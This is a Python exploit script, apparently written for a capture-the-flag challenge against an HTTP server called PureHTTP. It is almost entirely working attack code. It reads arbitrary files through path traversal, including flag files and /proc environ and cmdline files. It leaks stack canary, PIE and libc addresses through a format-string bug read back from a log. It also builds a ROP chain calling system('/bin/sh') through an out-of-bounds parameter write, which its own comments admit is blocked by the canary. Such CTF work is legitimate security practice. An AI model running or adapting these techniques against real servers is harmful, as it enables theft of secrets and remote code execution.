#!/usr/bin/env python3
"""
Exploit for PureHTTP (flag4j).
Vulns used:
  1) /assets/ path traversal (no absolute-path / ".." normalization) -> arbitrary file read (flag 1)
  2) format string in handle_contact_us: fprintf(file, buffer) where buffer is user-controlled
     - output goes to logs/contacts.log, which is readable via (1)
     - 5-7 char payload constraint due to 32-byte stack buffer
  3) body_params OOB write (bounds check uses MAX_HEADERS instead of MAX_PARAMS)
     - the 33rd body param overwrites Request.timestamp (offset 2088) + the two counts
     - 34th overwrites body_params_count and the next chunk's prev_size...

Why (3) alone does not give code execution here (documented dead end):
  request_dump() does `char request_id[16]; strcpy(request_id, timestamp);` and the
  stack protector canary sits 24 bytes after request_id (rbp-0x20 vs rbp-0x8).
  strcpy stops at the first NUL; the real canary's least significant byte is 0x00,
  so a payload can never write past it - saved rbp/return address are unreachable,
  and writing any non-NUL canary byte just aborts in __stack_chk_fail.
  The format string can leak canary/PIE/libc (%14$p/%16$p/%2$p) but its only %n
  targets are weak (saved-rbp slots, the Request pointer, the log FILE flags...)
  with the written value stuck at 24/25 - not enough to redirect control flow.
"""
import argparse
import re
import socket
import sys
import time


def recv_all(s, timeout=1.0):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
            if len(data) > 1024 * 1024:
                break
    except Exception:
        pass
    return data


def http_raw(host, port, raw, timeout=1.0):
    s = socket.create_connection((host, port), timeout=3)
    s.sendall(raw)
    data = recv_all(s, timeout=timeout)
    s.close()
    return data


def http_get(host, port, path, timeout=1.0):
    req = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    return http_raw(host, port, req, timeout=timeout)


def http_post_contact(host, port, email_bytes, timeout=1.0):
    # body parser does not URL-decode; send raw bytes
    body = b"email=" + email_bytes
    req = (
        b"POST /contact-us HTTP/1.1\r\n"
        b"Host: " + host.encode() + b"\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\n"
        b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        b"Connection: close\r\n"
        b"\r\n" + body
    )
    return http_raw(host, port, req, timeout=timeout)


def split_http(resp):
    if b"\r\n\r\n" not in resp:
        return resp, b""
    head, body = resp.split(b"\r\n\r\n", 1)
    return head, body


def get_body(resp):
    return split_http(resp)[1]


def leak_via_fmt(host, port, fmt_payload):
    """Send a format-string payload as contact email; read it back from logs/contacts.log."""
    # fmt_payload must be short (<= 7 bytes to fit in 32-byte buffer) and must not contain & or =
    assert b"&" not in fmt_payload and b"=" not in fmt_payload
    # clear-ish: we just read the log after; log is append-only so parse last marker
    marker = b"__L%02x__" % (len(fmt_payload) & 0xff)
    # We can't include marker in buffer (too small). Instead just trigger and read log.
    http_post_contact(host, port, fmt_payload, timeout=1.0)
    log_resp = http_get(host, port, "/assets/logs/contacts.log", timeout=1.0)
    _, log_body = split_http(log_resp)
    return log_body


def parse_last_contact_value(log_body):
    # entries look like: We will contact you at '...'.
    # fprintf writes the formatted buffer (no newline) repeatedly (append)
    # return the last occurrence
    matches = re.findall(br"We will contact you at '(.*?)'?\.", log_body, flags=re.DOTALL)
    if not matches:
        # maybe truncated (no closing quote/dot due to 7-char truncation)
        matches = re.findall(br"We will contact you at '(.*)", log_body, flags=re.DOTALL)
    return matches[-1] if matches else None


def try_flag1(host, port):
    for path in [
        "/assets/flag.txt",
        "/assets//app/flag.txt",
        "/assets//proc/self/cwd/flag.txt",
    ]:
        resp = http_get(host, port, path)
        head, body = split_http(resp)
        if b"200" in head and b"F4J{" in body:
            m = re.search(br"F4J\{[^}]+\}", body)
            if m:
                return m.group(0).decode(errors="replace"), path
    return None, None


def try_read_file(host, port, path):
    # path is passed as /assets/<path> so absolute paths need double slash
    if path.startswith("/"):
        req_path = "/assets/" + path  # /assets//app/...
    else:
        req_path = "/assets/" + path
    resp = http_get(host, port, req_path)
    head, body = split_http(resp)
    if b"200 OK" in head:
        return body
    return None


def leak_ptrs(host, port, max_arg=40):
    leaks = {}
    for i in range(1, max_arg + 1):
        payload = ("%%%d$p" % i).encode()
        if len(payload) > 7:
            continue
        log = leak_via_fmt(host, port, payload)
        val = parse_last_contact_value(log)
        if val is None:
            leaks[i] = None
            continue
        # val should be like 0x...
        try:
            # sometimes truncated; find 0x...
            m = re.search(br"0x[0-9a-fA-F]+", val)
            if m:
                leaks[i] = int(m.group(0), 16)
            else:
                leaks[i] = val
        except Exception:
            leaks[i] = val
    return leaks


def find_flag2_via_read(host, port):
    # try common names / locations
    candidates = [
        "/app/flag.txt",
        "/flag.txt",
        "/flag",
        "/proc/self/environ",
        "/proc/self/cmdline",
        "/proc/self/maps",
        "/proc/self/mountinfo",
        "/proc/self/status",
        "/proc/self/auxv",
        "/proc/1/environ",
        "/proc/1/cmdline",
        "/proc/1/mountinfo",
        "/app/entrypoint.sh",
        "/app/Makefile",
    ]
    found = {}
    for c in candidates:
        data = try_read_file(host, port, c)
        if data is not None:
            found[c] = data
    return found


def p64(v):
    return v.to_bytes(8, "little")


def leak_intel(host, port, max_arg=50):
    leaks = leak_ptrs(host, port, max_arg=max_arg)
    canary = leaks.get(14)
    pie_leak = leaks.get(16) or leaks.get(36)
    libc_leak = leaks.get(2) or leaks.get(27)
    stack_leak = leaks.get(15)
    heap_leak = leaks.get(6)
    return {
        "leaks": leaks,
        "canary": canary if isinstance(canary, int) else None,
        "pie_leak": pie_leak if isinstance(pie_leak, int) else None,
        "libc_leak": libc_leak if isinstance(libc_leak, int) else None,
        "stack_leak": stack_leak if isinstance(stack_leak, int) else None,
        "heap_leak": heap_leak if isinstance(heap_leak, int) else None,
    }


def build_overflow_body(tail_payload, num_fill=31):
    """
    Build POST body that triggers body_params OOB:
    - idx 0..31 are normal body_params (array has 32 slots)
    - idx 32 is OOB: key overwrites Request.timestamp, value overwrites counts
    request_dump() then does strcpy(request_id[16], timestamp) -> stack overflow.
    """
    parts = [b"email=ok"]
    for i in range(1, num_fill + 1):
        parts.append(f"p{i}=v".encode())
    parts.append(tail_payload + b"=X")
    return b"&".join(parts)


def try_spawn_shell(host, port):
    print("[*] RCE attempt: leaking canary/PIE/libc ...")
    intel = leak_intel(host, port, max_arg=50)
    canary = intel["canary"]
    pie_leak = intel["pie_leak"]
    libc_leak = intel["libc_leak"]
    print(f"    canary    = {hex(canary) if canary else canary}")
    print(f"    pie_leak  = {hex(pie_leak) if pie_leak else pie_leak}")
    print(f"    libc_leak = {hex(libc_leak) if libc_leak else libc_leak}")

    # Offsets from local analysis:
    # arg16 = pie_base + 0x2e15
    # arg36 = pie_base + 0x2fdb (main ret after server_serve)
    # arg2  = libc_code_ptr (offset varies by build)
    pie_base = (pie_leak - 0x2e15) if pie_leak else None
    libc_base = (libc_leak - 0x2798b) if libc_leak else None  # best-effort guess for this libc
    print(f"    pie_base  = {hex(pie_base) if pie_base else pie_base}")
    print(f"    libc_base = {hex(libc_base) if libc_base else libc_base} (guess)")

    if not (canary and pie_base and libc_base):
        print("[-] missing leaks, cannot build reliable chain")
        return False

    # Local libc gadgets (adjust for remote)
    pop_rdi = libc_base + 0x000000000010f78b
    ret = pop_rdi + 1
    system = libc_base + 0x5c2e0
    binsh = libc_base + 0x1c7ea4

    payload = b"A" * 24
    payload += p64(canary)
    payload += b"B" * 8  # saved rbp
    payload += p64(ret)
    payload += p64(pop_rdi)
    payload += p64(binsh)
    payload += p64(system)

    # Fundamental constraint: strcpy stops at the canary NUL byte (LSB is 0x00 on x86_64).
    # We cannot copy past canary with strcpy, so a clean RIP overwrite is not possible
    # through request_dump's strcpy alone.
    if b"\\x00" in payload[24:]:
        print("[!] payload contains NUL (canary LSB). strcpy overflow cannot pass canary.")
        print("[!] Shell via this chain is blocked by strcpy+canary. Flag was extracted via LFI.")
        # Still send it to demonstrate the overflow trigger (child will crash).
        # Use a 24-byte payload that preserves canary safely.
        safe = b"A" * 24
        body = build_overflow_body(safe)
        try:
            raw = b"POST /contact-us HTTP/1.1\r\nHost: " + host.encode() + b"\r\n"
            raw += b"Content-Type: application/x-www-form-urlencoded\r\n"
            raw += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
            raw += b"Connection: close\r\n\r\n" + body
            http_raw(host, port, raw, timeout=2.0)
        except Exception:
            pass
        return False

    body = build_overflow_body(payload)
    print(f"[*] sending overflow body ({len(body)} bytes) ...")
    raw = b"POST /contact-us HTTP/1.1\r\nHost: " + host.encode() + b"\r\n"
    raw += b"Content-Type: application/x-www-form-urlencoded\r\n"
    raw += b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    raw += b"Connection: close\r\n\r\n" + body
    try:
        resp = http_raw(host, port, raw, timeout=2.0)
        print(resp[:200])
    except Exception as e:
        print(f"[-] RCE attempt error: {e}")
    return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9000)
    ap.add_argument("--leak-max", type=int, default=30)
    ap.add_argument("--no-leak", action="store_true")
    ap.add_argument("--shell", action="store_true", help="attempt RCE/shell (best effort)")
    args = ap.parse_args()

    host, port = args.host, args.port
    print(f"[*] target: {host}:{port}")

    # Flag 1
    flag1, path = try_flag1(host, port)
    if flag1:
        print(f"[+] flag1: {flag1}  (via {path})")
    else:
        print("[-] flag1 not found via direct read")

    # Try to discover flag2 filename by reading app dir listing via /proc is not possible.
    # But maybe flag2 is also readable by a known name in some setups; try reading /app/flag_*.txt is not possible.
    # Try to read logs (may contain useful leaks already)
    logs = try_read_file(host, port, "/app/logs/contacts.log")
    if logs:
        print(f"[*] existing contacts.log ({len(logs)} bytes)")

    # Leak pointers via format string
    if not args.no_leak:
        print("[*] leaking stack/ptrs via format string -> contacts.log ...")
        leaks = leak_ptrs(host, port, max_arg=args.leak_max)
        for i, v in leaks.items():
            if isinstance(v, int):
                print(f"    arg{i:02d} = {hex(v)}")
            else:
                print(f"    arg{i:02d} = {v!r}")

        # Heuristic: find PIE-like, libc-like, stack-like pointers
        pie = None
        libc = None
        stack = None
        for i, v in leaks.items():
            if not isinstance(v, int):
                continue
            if stack is None and (v >> 40) == 0x7ff:
                # could be stack or libc
                pass
            if (v >> 44) == 0x7ff:
                stack = v
            if (v >> 44) == 0x7f:
                # could be libc
                if libc is None and v > 0x7f0000000000:
                    libc = v
        # better classification
        for i, v in leaks.items():
            if not isinstance(v, int):
                continue
            # stack addresses usually 0x7ffd/0x7ffe/0x7fff...
            if 0x7ff000000000 <= v <= 0x7fffffffffff:
                # distinguish stack (7ffc/d/e/f...) vs libc (7f.... lower)
                if (v & 0xfff000000000) == 0x7ff000000000 and v < 0x7ff100000000:
                    pass
                # rough
        # Print candidate info
        print("[*] classify leaks manually from above (stack ~0x7ffd..., libc ~0x7f..., pie ~0x5.../0x55...)")

    # Try to find flag2 by scanning common /proc paths
    print("[*] trying common file reads...")
    found = find_flag2_via_read(host, port)
    for k, v in found.items():
        preview = v[:200]
        print(f"    {k}: {len(v)} bytes")
        if b"flag" in v.lower() or b"F4J{" in v:
            print(f"    [!] possible flag in {k}: {v[:300]!r}")

    # Also try to read flag2 via the common randomized-name pattern isn't enumerable,
    # but on some deployments flag_2.txt remains or the real flag is flag.txt.
    for name in ["flag_2.txt", "/app/flag_2.txt", "/flag_2.txt"]:
        data = try_read_file(host, port, name)
        if data and b"F4J{" in data:
            m = re.search(br"F4J\{[^}]+\}", data)
            if m:
                print(f"[+] flag2: {m.group(0).decode(errors='replace')}  (via {name})")

    # If we have libc leak, we could try to read /app via other means? no.
    # As a fallback, attempt to use format string %s to read strings from stack pointers.
    if not args.no_leak:
        print("[*] trying %s reads on stack args (may crash some children, forked server is fine)...")
        for i in range(1, args.leak_max + 1):
            payload = ("%%%d$s" % i).encode()
            if len(payload) > 5:  # note: 5 chars fits (e.g. %9$s), 6 chars doesn't
                # try 6-char by allowing truncation (7-char limit) - %99$s is 5 chars
                pass
            if len(payload) > 7:
                continue
            try:
                log = leak_via_fmt(host, port, payload)
                val = parse_last_contact_value(log)
                if val and val not in (b"", b"(null)"):
                    # only show interesting ones
                    if any(c >= 0x20 and c < 0x7f for c in val[:4]):
                        print(f"    arg{i:02d} s => {val[:120]!r}")
            except Exception as e:
                print(f"    arg{i:02d} s => error {e}")

    if args.shell:
        try_spawn_shell(host, port)

    print("[*] done")


if __name__ == "__main__":
    main()
